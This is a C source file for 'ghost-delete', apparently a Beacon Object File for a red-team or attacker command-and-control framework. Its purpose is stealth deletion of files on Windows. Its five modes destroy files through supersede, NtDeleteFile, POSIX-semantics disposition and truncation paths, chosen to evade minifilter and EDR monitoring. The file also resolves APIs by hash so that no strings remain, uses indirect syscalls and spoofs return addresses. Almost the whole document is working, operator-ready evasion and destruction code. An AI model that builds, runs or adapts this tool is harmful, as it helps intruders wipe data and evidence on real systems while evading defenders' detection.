/*
 * ghost-delete -- Multi-mode stealth file deletion exploiting divergent
 *                 IRP generation across NT file disposition pathways.
 *
 * Novel primitive chain:
 *
 *   SUPERSEDE:  NtCreateFile with FILE_SUPERSEDE (disposition 0) and
 *   DELETE|SYNCHRONIZE access.  Content + ALL alternate data streams
 *   destroyed atomically within IRP_MJ_CREATE processing -- zero
 *   IRP_MJ_SET_INFORMATION generated.  Bypasses read-only attribute
 *   without requiring a separate attribute-clear step.  Minifilters
 *   monitoring FileDispositionInformation (class 13) or
 *   FileDispositionInformationEx (class 64) never fire.
 *
 *   DIRECT:  NtDeleteFile -- single-call file removal that internally
 *   uses a stack-allocated dummy file object (FO_HANDLE_CREATED never
 *   set).  No handle visible to ObRegisterCallbacks kernel callbacks.
 *   Sends IRP_MJ_CREATE + IRP_MJ_CLEANUP + IRP_MJ_CLOSE, zero
 *   IRP_MJ_SET_INFORMATION.
 *
 *   POSIX:  NtSetInformationFile(FileDispositionInformationEx, class 64)
 *   with FILE_DISPOSITION_DELETE | FILE_DISPOSITION_POSIX_SEMANTICS
 *   (0x3) or additionally FILE_DISPOSITION_IGNORE_READONLY_ATTRIBUTE
 *   (0x13 for read-only files).  Name removed from namespace
 *   immediately on last handle close -- no delete-pending window.
 *
 *   TRUNCATE:  NtSetInformationFile with FileAllocationInformation
 *   (class 19) + FileEndOfFileInformation (class 20) to zero.
 *   Destroys file content via truncation.  USN journal records
 *   USN_REASON_DATA_TRUNCATION, not a delete reason.  Minifilters
 *   monitoring class 13 (FileDispositionInformation) do NOT trigger.
 *
 *   COMBO:  Supersede (destroy content + all ADS without SET_INFO IRP)
 *   then NtDeleteFile (remove directory entry without creating a handle).
 *   Maximum stealth: zero IRP_MJ_SET_INFORMATION across the entire
 *   delete lifecycle.
 *
 * All NT APIs resolved via PEB walk + DJB2 hash (zero string residue).
 * All syscalls dispatched via Hell's Hall SSN resolution + indirect
 * syscall gadget in ntdll.  Return-address spoofing on all calls
 * except NtCreateFile (11-param, exceeds SCALL10 limit).
 *
 * Args (operator):
 *   1. short:    mode (0=supersede, 1=direct, 2=posix, 3=truncate, 4=combo)
 *   2. z-string: file path (DOS path, e.g. C:\path\file.txt)
 *   3. short:    flags (optional, bit 0 = force read-only bypass in posix mode)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * NT structures (defined here to avoid winternl.h dependency)
 * ====================================================================== */

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG     Length;
    HANDLE    RootDirectory;
    BOF_USTR *ObjectName;
    ULONG     Attributes;
    PVOID     SecurityDescriptor;
    PVOID     SecurityQualityOfService;
} BOF_OA;

typedef struct {
    union {
        NTSTATUS  Status;
        PVOID     Pointer;
    };
    ULONG_PTR Information;
} BOF_IOSB;

typedef struct {
    LARGE_INTEGER CreationTime;
    LARGE_INTEGER LastAccessTime;
    LARGE_INTEGER LastWriteTime;
    LARGE_INTEGER ChangeTime;
    ULONG         FileAttributes;
} BOF_BASIC_INFO;

/* ======================================================================
 * Constants
 * ====================================================================== */

#define BOF_OBJ_CI              0x00000040u
#define BOF_FILE_SUPERSEDE      0u            /* CreateDisposition = FILE_SUPERSEDE */
#define BOF_FILE_OPEN           1u
#define BOF_FILE_NON_DIR        0x00000040u
#define BOF_FILE_SYNC_NONALERT  0x00000020u

/* FileInformationClass values */
#define BOF_FileBasicInfo       4u
#define BOF_FileAllocInfo       19u
#define BOF_FileEofInfo         20u
#define BOF_FileDisposExInfo    64u

/* FileDispositionInformationEx flags */
#define DISP_DELETE             0x00000001u
#define DISP_POSIX             0x00000002u
#define DISP_IGNORE_RO         0x00000010u

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * Additional DJB2 hash constants
 * ====================================================================== */

#define H_NtCreateFile           0x15a5ecdbu
#define H_NtOpenFile             0xc29c5019u
#define H_NtDeleteFile           0xd914861au
#define H_NtSetInformationFile   0x6e88b479u

/* ======================================================================
 * NtCreateFile (11 params) -- exceeds SCALL10 spoof limit.
 * Dispatch through sc_stub without spoof trampoline.
 * NtCreateFile fires IRP_MJ_CREATE which is unavoidable and benign.
 * ====================================================================== */

#if defined(_WIN64) && !defined(TEST)

#undef ISYSCALL11
#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    (sc_prepare(e), ((NTSTATUS (*)(ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR,ULONG_PTR, \
        ULONG_PTR))sc_stub)( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11)))

#else

typedef NTSTATUS (NTAPI *FN_SC_11)(
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR, ULONG_PTR,
    ULONG_PTR);

#define ISYSCALL11(e, a1,a2,a3,a4,a5,a6,a7,a8,a9,a10,a11) \
    ((FN_SC_11)((e)->fn_addr))( \
        (ULONG_PTR)(a1),(ULONG_PTR)(a2),(ULONG_PTR)(a3),(ULONG_PTR)(a4), \
        (ULONG_PTR)(a5),(ULONG_PTR)(a6),(ULONG_PTR)(a7),(ULONG_PTR)(a8), \
        (ULONG_PTR)(a9),(ULONG_PTR)(a10),(ULONG_PTR)(a11))

#endif

/* Non-zero init -- stability.  Volatile for cli4bofs EAX zeroing. */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers (no CRT dependency)
 * ====================================================================== */

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/* Build NT object path (\??\<dos_path>) from operator-supplied DOS path. */
static int build_nt_path(const char *dos, int dosLen,
                         wchar_t *buf, int bufMax,
                         BOF_USTR *us)
{
    int i, pos = 0;
    if (bufMax < 6) return 0;
    buf[pos++] = L'\\';
    buf[pos++] = L'?';
    buf[pos++] = L'?';
    buf[pos++] = L'\\';
    for (i = 0; i < dosLen && dos[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)dos[i];
    buf[pos] = L'\0';
    us->Length        = (USHORT)(pos * sizeof(wchar_t));
    us->MaximumLength = us->Length + sizeof(wchar_t);
    us->Buffer        = buf;
    return 1;
}

/* ======================================================================
 * Mode 0: SUPERSEDE
 *
 * NtCreateFile with FILE_SUPERSEDE disposition + DELETE|SYNCHRONIZE.
 * Destroys content + all ADS within IRP_MJ_CREATE processing.
 * Zero IRP_MJ_SET_INFORMATION generated.
 * Bypasses FILE_ATTRIBUTE_READONLY without clearing it first.
 * Leaves a zero-byte file entry (follow with NtDeleteFile to remove).
 * ====================================================================== */

static NTSTATUS do_supersede(SC_ENTRY *sc_cf, SC_ENTRY *sc_cl,
                             BOF_OA *oa)
{
    HANDLE   hFile = NULL;
    BOF_IOSB iosb;
    NTSTATUS st;

    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL11(sc_cf,
        &hFile,
        (ULONG_PTR)(0x00010000u /* DELETE */ | 0x00100000u /* SYNCHRONIZE */),
        oa,
        &iosb,
        NULL,                               /* AllocationSize      */
        (ULONG_PTR)FILE_ATTRIBUTE_NORMAL,
        (ULONG_PTR)0,                       /* ShareAccess (excl.) */
        (ULONG_PTR)BOF_FILE_SUPERSEDE,
        (ULONG_PTR)(BOF_FILE_NON_DIR | BOF_FILE_SYNC_NONALERT),
        NULL,                               /* EaBuffer            */
        (ULONG_PTR)0);                      /* EaLength            */
    if (st != 0) return st;

    ISYSCALL1(sc_cl, hFile);
    return 0;
}

/* ======================================================================
 * Mode 1: DIRECT (NtDeleteFile)
 *
 * Single-call file removal.  Kernel uses a stack-allocated dummy file
 * object -- no handle created through ObpCreateHandle.
 * Sends IRP_MJ_CREATE + IRP_MJ_CLEANUP + IRP_MJ_CLOSE internally.
 * Zero IRP_MJ_SET_INFORMATION.
 * Fails on read-only files (STATUS_CANNOT_DELETE, 0xC0000121).
 * ====================================================================== */

static NTSTATUS do_direct(SC_ENTRY *sc_df, BOF_OA *oa)
{
    return ISYSCALL1(sc_df, oa);
}

/* ======================================================================
 * Mode 2: POSIX
 *
 * NtOpenFile + NtSetInformationFile(FileDispositionInformationEx).
 * FILE_DISPOSITION_DELETE | FILE_DISPOSITION_POSIX_SEMANTICS (0x3).
 * With force_ro flag: additionally FILE_DISPOSITION_IGNORE_READONLY (0x13).
 * Name removed from namespace immediately on last handle close.
 * ====================================================================== */

static NTSTATUS do_posix(SC_ENTRY *sc_of, SC_ENTRY *sc_si, SC_ENTRY *sc_cl,
                         BOF_OA *oa, int force_ro)
{
    HANDLE   hFile = NULL;
    BOF_IOSB iosb;
    NTSTATUS st;
    ULONG    flags;

    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL6(sc_of,
        &hFile,
        (ULONG_PTR)(0x00010000u /* DELETE */ | 0x00100000u /* SYNCHRONIZE */),
        oa,
        &iosb,
        (ULONG_PTR)(FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE),
        (ULONG_PTR)(BOF_FILE_NON_DIR | BOF_FILE_SYNC_NONALERT));
    if (st != 0) return st;

    flags = DISP_DELETE | DISP_POSIX;
    if (force_ro) flags |= DISP_IGNORE_RO;

    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL5(sc_si,
        hFile, &iosb, &flags, (ULONG_PTR)sizeof(flags),
        (ULONG_PTR)BOF_FileDisposExInfo);
    ISYSCALL1(sc_cl, hFile);
    return st;
}

/* ======================================================================
 * Mode 3: TRUNCATE
 *
 * NtOpenFile + NtSetInformationFile(FileAllocationInformation, 0) +
 * NtSetInformationFile(FileEndOfFileInformation, 0).
 * Destroys content.  USN journal records DATA_TRUNCATION, not delete.
 * Minifilters monitoring class 13 (FileDispositionInformation) do NOT
 * trigger.  Read-only files need attribute-clear pre-step.
 * ====================================================================== */

static NTSTATUS do_truncate(SC_ENTRY *sc_of, SC_ENTRY *sc_si, SC_ENTRY *sc_cl,
                            BOF_OA *oa, int force_ro)
{
    HANDLE   hFile = NULL;
    HANDLE   hAttr = NULL;
    BOF_IOSB iosb;
    NTSTATUS st;
    LARGE_INTEGER zero;

    zero.QuadPart = 0;

    /* If force_ro: clear read-only attribute first via FILE_WRITE_ATTRIBUTES. */
    if (force_ro) {
        BOF_BASIC_INFO bi;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL6(sc_of,
            &hAttr,
            (ULONG_PTR)(0x00000100u /* FILE_WRITE_ATTRIBUTES */ | 0x00100000u),
            oa,
            &iosb,
            (ULONG_PTR)(FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE),
            (ULONG_PTR)(BOF_FILE_NON_DIR | BOF_FILE_SYNC_NONALERT));
        if (st != 0) return st;

        bof_zero((volatile BYTE *)&bi, sizeof(bi));
        bi.FileAttributes = FILE_ATTRIBUTE_NORMAL;
        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        st = ISYSCALL5(sc_si,
            hAttr, &iosb, &bi, (ULONG_PTR)sizeof(bi),
            (ULONG_PTR)BOF_FileBasicInfo);
        ISYSCALL1(sc_cl, hAttr);
        hAttr = NULL;
        if (st != 0) return st;
    }

    /* Open for FILE_WRITE_DATA to perform truncation. */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL6(sc_of,
        &hFile,
        (ULONG_PTR)(0x00000002u /* FILE_WRITE_DATA */ | 0x00100000u),
        oa,
        &iosb,
        (ULONG_PTR)(FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE),
        (ULONG_PTR)(BOF_FILE_NON_DIR | BOF_FILE_SYNC_NONALERT));
    if (st != 0) return st;

    /* FileAllocationInformation (class 19) = 0 */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL5(sc_si,
        hFile, &iosb, &zero, (ULONG_PTR)sizeof(zero),
        (ULONG_PTR)BOF_FileAllocInfo);
    if (st != 0) {
        ISYSCALL1(sc_cl, hFile);
        return st;
    }

    /* FileEndOfFileInformation (class 20) = 0 */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    st = ISYSCALL5(sc_si,
        hFile, &iosb, &zero, (ULONG_PTR)sizeof(zero),
        (ULONG_PTR)BOF_FileEofInfo);
    ISYSCALL1(sc_cl, hFile);
    return st;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    datap       parser;
    short       mode;           /* 0=supersede 1=direct 2=posix 3=truncate 4=combo */
    char       *path    = NULL;
    int         pathLen = 0;
    short       flags   = 0;

    PVOID       ntdll   = NULL;

    SC_ENTRY    sc_cf;          /* NtCreateFile          */
    SC_ENTRY    sc_of;          /* NtOpenFile            */
    SC_ENTRY    sc_df;          /* NtDeleteFile          */
    SC_ENTRY    sc_si;          /* NtSetInformationFile  */
    SC_ENTRY    sc_cl;          /* NtClose               */

    NTSTATUS    st;

    wchar_t     ntPath[520];
    BOF_USTR    us;
    BOF_OA      oa;

    /* ---- Parse operator arguments ---------------------------------- */
    if (!args || len < 4) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);
    path = BeaconDataExtract(&parser, &pathLen);

    if (!path || pathLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no path");
        g_init = 0; return;
    }

    /* Optional flags argument (bit 0 = force read-only bypass). */
    if (BeaconDataLength(&parser) >= 2)
        flags = BeaconDataShort(&parser);

    if (mode < 0 || mode > 4) {
        BeaconPrintf(CALLBACK_ERROR, "bad mode");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---------------- */
    ntdll = resolve_module(H_NTDLL_DLL);
    if (!ntdll) {
        BeaconPrintf(CALLBACK_ERROR, "resolve failed");
        g_init = 0; return;
    }

    /* ---- NT API resolution (SSN + function address) ---------------- */
    if (!sc_resolve(ntdll, H_NtCreateFile,         &sc_cf) ||
        !sc_resolve(ntdll, H_NtOpenFile,           &sc_of) ||
        !sc_resolve(ntdll, H_NtDeleteFile,         &sc_df) ||
        !sc_resolve(ntdll, H_NtSetInformationFile, &sc_si) ||
        !sc_resolve(ntdll, H_NtClose,              &sc_cl)) {
        BeaconPrintf(CALLBACK_ERROR, "NT resolve failed");
        g_init = 0; return;
    }

    /* ---- Indirect syscall gadget + return-address spoof ------------ */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget failed");
        g_init = 0; return;
    }
    init_spoof(sc_cl.fn_addr);

    /* ---- Build NT object path (\??\<dos_path>) --------------------- */
    if (!build_nt_path(path, pathLen, ntPath, 520, &us)) {
        BeaconPrintf(CALLBACK_ERROR, "path failed");
        g_init = 0; return;
    }

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length      = sizeof(oa);
    oa.ObjectName  = &us;
    oa.Attributes  = BOF_OBJ_CI;

    /* ---- Dispatch by mode ------------------------------------------ */
    switch (mode) {
    case 0: /* SUPERSEDE */
        st = do_supersede(&sc_cf, &sc_cl, &oa);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "supersede: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }
        BeaconPrintf(CALLBACK_OUTPUT, "supersede ok");
        break;

    case 1: /* DIRECT */
        st = do_direct(&sc_df, &oa);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "direct: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }
        BeaconPrintf(CALLBACK_OUTPUT, "direct ok");
        break;

    case 2: /* POSIX */
        st = do_posix(&sc_of, &sc_si, &sc_cl, &oa, flags & 1);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "posix: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }
        BeaconPrintf(CALLBACK_OUTPUT, "posix ok");
        break;

    case 3: /* TRUNCATE */
        st = do_truncate(&sc_of, &sc_si, &sc_cl, &oa, flags & 1);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "truncate: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }
        BeaconPrintf(CALLBACK_OUTPUT, "truncate ok");
        break;

    case 4: /* COMBO: supersede then NtDeleteFile */
        st = do_supersede(&sc_cf, &sc_cl, &oa);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "combo-s: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }
        st = do_direct(&sc_df, &oa);
        if (st != 0) {
            BeaconPrintf(CALLBACK_ERROR, "combo-d: 0x%08lx", (unsigned long)st);
            g_init = 0; return;
        }
        BeaconPrintf(CALLBACK_OUTPUT, "combo ok");
        break;
    }

    g_init = 0;
#endif /* _WIN64 */
}
